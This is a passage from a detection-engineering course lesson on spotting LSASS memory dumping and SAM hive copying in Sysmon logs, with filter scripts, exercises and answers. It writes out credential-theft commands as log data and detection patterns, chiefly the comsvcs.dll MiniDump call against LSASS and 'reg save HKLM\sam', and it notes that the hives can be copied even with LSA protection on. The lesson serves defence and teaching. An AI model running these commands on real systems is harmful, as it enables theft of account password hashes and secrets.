{"src":"run","time":"13:32:43","source":"C:\\Program Files (x86)\\ossec-agent\\wazuh-agent.exe","user":"NT AUTHORITY\\SYSTEM","access":"0x1410"}
{"src":"run","time":"13:35:02","source":"C:\\Windows\\System32\\VBoxService.exe","user":"NT AUTHORITY\\SYSTEM","access":"0x1400"}
{"src":"sample","time":"13:40:00","source":"C:\\Windows\\system32\\svchost.exe","user":"NT AUTHORITY\\SYSTEM","access":"0x1000"}
{"src":"sample","time":"13:41:00","source":"C:\\Users\\Public\\upd.exe","user":"NSLAB\\jlee","access":"0x1010"}
EOF2
# Write the filter: keep events whose access mask has bit 0x10 (read memory) and whose source isn't allowed
cat > lsassread.py <<'EOF2'
import json
ALLOWED = ("\\msmpeng.exe", "\\svchost.exe", "\\vboxservice.exe")
for line in open("access.jsonl"):
    e = json.loads(line)
    if int(e["access"], 16) & 0x10 and not e["source"].lower().endswith(ALLOWED):
        print(e["time"], e["access"], e["user"], e["source"])
EOF2
# Run it
python3 lsassread.py
```

```text
13:37:11 0x1fffff NSLAB\Administrator C:\Windows\system32\rundll32.exe
13:37:11 0x1410 NSLAB\Administrator C:\Windows\system32\rundll32.exe
13:37:11 0x1410 NT AUTHORITY\NETWORK SERVICE C:\Windows\system32\wbem\wmiprvse.exe
13:32:43 0x1410 NT AUTHORITY\SYSTEM C:\Program Files (x86)\ossec-agent\wazuh-agent.exe
13:41:00 0x1010 NSLAB\jlee C:\Users\Public\upd.exe
```

`int(e["access"], 16)` reads the hex string as a number, `& 0x10` keeps bit `0x10`, and `endswith` accepts a tuple, so one call checks all three allowed names (the source is lowercased first). Expected: five lines, the two `rundll32` handles, `wmiprvse`, the Wazuh agent and the sample `upd.exe`; `VBoxService` (`0x1400`) and `svchost` (`0x1000`) don't have the read bit. Now change the script so the Wazuh agent is allowed only by its full path and only as `NT AUTHORITY\SYSTEM`, run it, and decide what you would do about `wmiprvse.exe`.

If it differs: `SyntaxError` usually means the indentation inside the script was changed when pasting; each line under `for` starts with four spaces, the line under `if` with eight.

**Part 2: Find the attempts the protected process never logged**

Purpose: show that against a protected LSASS, process creation is the attempt's only trail, and catch the SAM route with the same filter.

Do: write the Sysmon Event ID 1 records from the run plus two made-up ones to a file, then filter them:

**Linux**

```bash
# Move into the lab folder
cd ~/mClab/lsass
# Write six process-creation events: four from the lab run, two made-up samples
cat > proc.jsonl <<'EOF2'
{"src":"run","time":"11:54:52","user":"NSLAB\\jlee","integrity":"Medium","cmd":"\"powershell.exe\" & {C:\\Windows\\System32\\rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump (Get-Process lsass).id $env:TEMP\\lsass-comsvcs.dmp full}"}
{"src":"run","time":"11:55:35","user":"NSLAB\\jlee","integrity":"Medium","cmd":"rundll32.exe  C:\\windows\\System32\\comsvcs.dll, MiniDump 808 C:\\Users\\jlee\\AppData\\Local\\Temp\\lsass-comsvcs.dmp full"}
{"src":"run","time":"12:09:42","user":"NSLAB\\Administrator","integrity":"High","cmd":"rundll32.exe  C:\\windows\\System32\\comsvcs.dll, MiniDump 808 C:\\Users\\ADMINI~1.TES\\AppData\\Local\\Temp\\lsass-comsvcs.dmp full"}
{"src":"run","time":"12:11:12","user":"NSLAB\\Administrator","integrity":"High","cmd":"reg  save HKLM\\sam C:\\Users\\ADMINI~1.TES\\AppData\\Local\\Temp\\sam"}
{"src":"sample","time":"12:30:00","user":"NSLAB\\Administrator","integrity":"High","cmd":"reg  save HKLM\\software C:\\Backup\\software.hiv"}
{"src":"sample","time":"12:31:00","user":"NT AUTHORITY\\SYSTEM","integrity":"System","cmd":"rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL"}
EOF2
# Print the creations that call MiniDump in comsvcs.dll or save one of the three credential hives (any case)
jq -r 'select(.cmd | test("comsvcs\\.dll.*minidump|reg(\\.exe)?\"?\\s+save\\s+hklm\\\\(sam|system|security)"; "i")) | [.time, .user, .integrity, .cmd] | join("  ")' proc.jsonl
```

```text
11:54:52  NSLAB\jlee  Medium  "powershell.exe" & {C:\Windows\System32\rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).id $env:TEMP\lsass-comsvcs.dmp full}
11:55:35  NSLAB\jlee  Medium  rundll32.exe  C:\windows\System32\comsvcs.dll, MiniDump 808 C:\Users\jlee\AppData\Local\Temp\lsass-comsvcs.dmp full
12:09:42  NSLAB\Administrator  High  rundll32.exe  C:\windows\System32\comsvcs.dll, MiniDump 808 C:\Users\ADMINI~1.TES\AppData\Local\Temp\lsass-comsvcs.dmp full
12:11:12  NSLAB\Administrator  High  reg  save HKLM\sam C:\Users\ADMINI~1.TES\AppData\Local\Temp\sam
```

Inside a `jq` string, a regular-expression backslash is written twice and a literal backslash four times. Expected: four lines, all from the run, and neither sample. Then answer: of these four attempts, which actually read anything? Use the worked examples. And why is the administrator's `reg save HKLM\software` backup not matched, while the same command on `HKLM\sam` is?

If it differs: no output usually means a quote changed while pasting; `jq . proc.jsonl` shows whether each line parses.

**Part 3: Run the pair yourself (optional, Windows lab VM)**

Purpose: reproduce the refusals and the gap in your own isolated VM.

Do: in a snapshotted Windows 11 lab VM with Sysmon and Invoke-AtomicRedTeam installed as in [Testing detections with adversary emulation](../15_Detection_engineering/15-05_adversary-emulation.md) (Lesson 15.5), network disconnected, first read `RunAsPPL` and WinInit event 12. Then run attempts 1 to 4 as in the worked examples, check Sysmon for Event ID 10 and add the `lsass.exe` include rule if it's missing, run the SAM test and the `reg save` search, and clean up both tests. Switching LSA protection off is optional; if you do it, delete the dump file as soon as you've noted its size. Revert the snapshot at the end.

Expected: the same shape as the lesson. Your VM may differ: if `RunAsPPL` isn't set, attempt 4 will write a dump file, which tells you something important about that machine.

If it differs: if `Invoke-AtomicTest` isn't found, run the execution-policy line from [Testing detections with adversary emulation](../15_Detection_engineering/15-05_adversary-emulation.md) (Lesson 15.5) in this window first. If Sysmon `-c` seems to hang, add `-accepteula`.

## Summary

- An ordinary user can't read LSASS; an administrator normally can, which is why ATT&CK says administrators and SYSTEM harvest it.
- On the lab VM three protective layers refused an administrator's the `comsvcs.dll` dump: AMSI for the PowerShell routes, Defender's behavior monitoring for `cmd.exe`, and LSA protection when Defender was off. Each fails differently: an antivirus message, "Access is denied", or a silent exit code 0.
- LSA protection (`RunAsPPL`, checked with WinInit event 12) makes LSASS a protected process that refuses memory-read rights to every ordinary process; with it switched off in the lab, one built-in command wrote an 81 MB dump.
- A refused attempt leaves no Sysmon Event ID 10; its only Sysmon trail is the process creation.
- The VM's community Sysmon configuration collected no Event ID 10 at all; one include rule for `lsass.exe` fixed it. A detection on the read bit (`0x10`) of the access mask caught the dump and two pieces of noise to tune.
- LSA protection doesn't cover the SAM, SYSTEM and SECURITY hives: `reg save` copied them with protection on, and a process-creation rule caught it.
- After a real dump or hive copy, treat every account the machine held as stolen: disable or reset them all, administrators first, and end their sessions.

### Key terms

- **Access mask:** The set of rights a program asks for when it opens an object such as a process, written as bits added together (for example `0x1410`).
- **LSA protection:** The Windows setting (`RunAsPPL`) that runs LSASS as a protected process, so ordinary processes can't read its memory or inject code into it.
- **Antimalware Scan Interface (AMSI):** The Windows interface that lets installed antivirus inspect script content, such as a PowerShell line, just before it runs.
- **Event ID 10:** Sysmon's ProcessAccess event, written when one process opens another, with the source, target and granted access mask.
- **Credential Guard:** A Windows feature that uses virtualization-based security to keep LSA secrets in an isolated environment; supported on Enterprise and Education editions.
- **SAM hive:** The registry hive holding the Security Accounts Manager database of local accounts and their password hashes.

## Check your answers

1. **The Antimalware Scan Interface (AMSI).** PowerShell hands the whole line to Defender before running any of it, so nothing on the line ran. `cmd.exe` doesn't pass its command lines through AMSI, so attempt 2 started `rundll32`; it failed because an ordinary user can't read LSASS.
2. **Sysmon had no process-creation event for `rundll32.exe` for the administrator attempts made with Defender on**, so the process never started; Defender's detection list showed `HackTool:Win32/DumpLsass.H` at those times. With real-time protection off, `rundll32` did start (Event ID 1 at 12:09:42) and still wrote nothing.
3. **Only that `rundll32` itself ran;** it doesn't report whether the function it called worked. Check for the file (`dir`, `Test-Path`) and, in the logs, for an Event ID 10 with read rights.
4. **The protected process refused the memory-read rights before any handle was created,** and Sysmon logs handles that were opened. The attempt shows only as Event ID 1, the `rundll32` process creation with `comsvcs.dll, MiniDump` on its command line.
5. **Because almost every handle to LSASS is harmless,** like the 25 `svchost.exe` handles with `0x1000`. A dump has to read memory, which needs `PROCESS_VM_READ`, bit `0x10`; testing that bit removes the routine queries without listing them, and `VBoxService`'s `0x1400` dropped out on its own.
6. **LSA protection guards the LSASS process, not the registry.** `reg.exe` saved the SAM, SYSTEM and SECURITY hives as an administrator without touching LSASS, and Microsoft's Credential Guard page says the SAM isn't protected by Credential Guard either. Sysmon Event ID 1 with a `reg save` pattern caught all three commands.

**Try it answers.**

1. Part 1: five lines print. To allow the Wazuh agent narrowly, change the test so a source is skipped only when it equals `c:\program files (x86)\ossec-agent\wazuh-agent.exe` (lowercased) and the user is `NT AUTHORITY\SYSTEM`, for example with `allowed_exact = {("c:\\program files (x86)\\ossec-agent\\wazuh-agent.exe", "NT AUTHORITY\\SYSTEM")}` and `(e["source"].lower(), e["user"]) not in allowed_exact` added to the `if`. For `wmiprvse.exe`, don't allowlist yet: it touched LSASS in the same second as the attack and the lab didn't establish why. Keep it as an alert of lower severity, or find which WMI query caused it, before deciding. The sample `upd.exe` (`0x1010`, read plus limited query) from a user folder is exactly what the rule exists for.
2. Part 2: four lines print, and none of the four read anything. 11:54:52 was blocked by AMSI before `rundll32` ran (its command line is inside a PowerShell wrapper Sysmon recorded); 11:55:35 was Jordan, who can't read LSASS; 12:09:42 was refused by LSA protection; 12:11:12 didn't touch LSASS at all, but it did copy the SAM hive, so it's the one that succeeded. The `HKLM\software` backup isn't matched because the pattern names only `sam`, `system` and `security`, the three hives the test's description says hold local account hashes, cached credentials and LSA secrets. The SAM hive holds the hashes of the local accounts. So change those passwords, on every machine that shares them.
3. Part 3: the shape should match: antivirus message, "Access is denied", silent failure, a dump only with LSA protection off, and the SAM hives saved with it on. Times, process IDs and counts will be your own.

## Sources and further reading

Sources and facts checked as of November 27, 2026. The lab run was on November 26, 2026 in the course's Win11-Eval VM (registry DisplayVersion 26H2, build 26300.9711, Windows PowerShell 5.1, domain NSLAB, Sysmon v15.22, Defender signatures 1.463.481.0); every output above is copied from its screenshots.

- MITRE ATT&CK, [OS Credential Dumping: LSASS Memory, T1003.001](https://attack.mitre.org/techniques/T1003/001/) (Enterprise ATT&CK v20.1 data, version 1.5 of the technique): harvesting by an administrative user or SYSTEM, the `comsvcs.dll` MiniDump procedure, and the mitigations (Credential Access Protection, Privileged Process Integrity, Privileged Account Management, Behavior Prevention on Endpoint).
- MITRE ATT&CK, [OS Credential Dumping: Security Account Manager, T1003.002](https://attack.mitre.org/techniques/T1003/002/).
- Red Canary, [Atomic Red Team T1003.001](https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1003.001/T1003.001.yaml) and [T1003.002](https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1003.002/T1003.002.yaml) (checked November 26, 2026): T1003.001 test 2 "Dump LSASS.exe Memory using comsvcs.dll" (command, cleanup, elevation required) and T1003.002 test 1 "Registry dump of SAM, creds, and secrets".
- Microsoft Learn, [Configure added LSA protection](https://learn.microsoft.com/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection): what it prevents, `RunAsPPL` values 1 and 2, WinInit event 12, the automatic-enablement criteria, audit mode, and switching it off.
- Microsoft Learn, [Cached and Stored Credentials Technical Overview](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/hh994565(v=ws.11)) (read January 2, 2027): LSA secrets include the password of the computer's own domain account and the passwords of services.
- Microsoft Learn, [Process security and access rights](https://learn.microsoft.com/windows/win32/procthread/process-security-and-access-rights): `PROCESS_VM_READ` (0x0010), `PROCESS_QUERY_INFORMATION` (0x0400), `PROCESS_QUERY_LIMITED_INFORMATION` (0x1000), `PROCESS_ALL_ACCESS`, and the rights a protected process refuses.
- Microsoft Learn, [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) (v15.22 in the lab; v15.31 came out December 15, 2026, so a fresh install prints newer numbers): Event ID 10 ProcessAccess and its logging volume, Event ID 1, Event ID 255, `-c` and `-accepteula`.
- Microsoft Learn, [Credential Guard overview](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/): what it protects, its requirement for virtualization-based security, supported editions, and that it doesn't protect the SAM.
- Microsoft Learn, [Attack surface reduction rules reference](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference): the rule that blocks credential stealing from LSASS (no ASR rules were configured on the lab VM).
- Process access mask values in the worked examples come from the run's own Sysmon events.

---

Previous: [Ransomware precursors: inhibiting recovery](C-02_ransomware-precursors-inhibiting-recovery.md) (Lesson C.2)

[Elective C overview](00_Module_overview.md)

Next: [Kerberoasting end to end](C-04_kerberoasting-end-to-end.md) (Lesson C.4)
